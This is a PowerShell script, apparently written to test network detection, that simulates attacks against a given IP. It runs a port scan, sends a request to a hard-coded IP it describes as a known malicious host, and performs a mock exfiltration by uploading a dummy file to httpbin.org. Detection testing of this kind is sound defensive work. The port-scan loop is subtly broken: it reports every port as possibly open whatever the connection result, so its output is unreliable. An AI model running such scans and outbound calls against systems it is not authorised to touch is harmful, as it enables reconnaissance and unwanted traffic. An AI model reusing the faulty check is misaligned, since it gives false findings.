[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string] $TargetIpAddress
)

Write-Host "--- Starting Network Attack Simulation against $TargetIpAddress ---" -ForegroundColor Yellow

#-------------------------------------------------
# Simulation 1: Port Scan
# Description: This mimics an attacker probing for open ports.
# We will attempt to connect to 25 common but likely closed ports.
# The NSG should deny these attempts, creating a detectable log pattern.
#-------------------------------------------------
Write-Host "[+] Simulating Port Scan..."
$portsToScan = 20, 21, 22, 23, 25, 53, 80, 110, 135, 139, 443, 445, 1433, 1434, 3306, 3389, 5900, 8080, 8443, 9000, 500, 1701, 1723, 4500, 5060

foreach ($port in $portsToScan) {
    try {
        # We use a short timeout because we expect failure. -ErrorAction SilentlyContinue suppresses the error messages.
        Test-NetConnection -ComputerName $TargetIpAddress -Port $port -InformationLevel "Quiet" -TimeoutSeconds 1 -ErrorAction SilentlyContinue
        Write-Host "  - Port $port might be open." -ForegroundColor Green
    }
    catch {
        # This is the expected outcome for most ports
    }
}
Write-Host "[+] Port Scan simulation complete."

#-------------------------------------------------
# Simulation 2: Communication with a Known Malicious IP
# Description: This mimics a compromised host "calling home" or an external attacker.
# We will attempt to send traffic to an IP that Microsoft's Threat Intelligence identifies as malicious.
# Traffic Analytics will enrich the flow logs, flagging this IP.
#-------------------------------------------------
Write-Host "[+] Simulating traffic to a known malicious IP..."
$maliciousTestIp = "40.76.5.106" # This is a test IP provided by Microsoft for this purpose
Invoke-WebRequest -Uri "http://$maliciousTestIp" -TimeoutSec 5 -ErrorAction SilentlyContinue
Write-Host "[+] Malicious IP communication simulation complete."

#-------------------------------------------------
# Simulation 3: Potential Data Exfiltration
# Description: This mimics sending a larger-than-usual amount of data outbound.
# We create a small dummy file and "upload" it to a public test endpoint.
#-------------------------------------------------
Write-Host "[+] Simulating potential data exfiltration..."
New-Item -Path "dummy_data.txt" -ItemType File -Value ("A" * 500KB) -Force | Out-Null
Invoke-RestMethod -Uri "https://httpbin.org/post" -Method Post -InFile "dummy_data.txt" -ErrorAction SilentlyContinue
Remove-Item "dummy_data.txt"
Write-Host "[+] Data exfiltration simulation complete."

Write-Host "--- Simulation Finished ---" -ForegroundColor Green

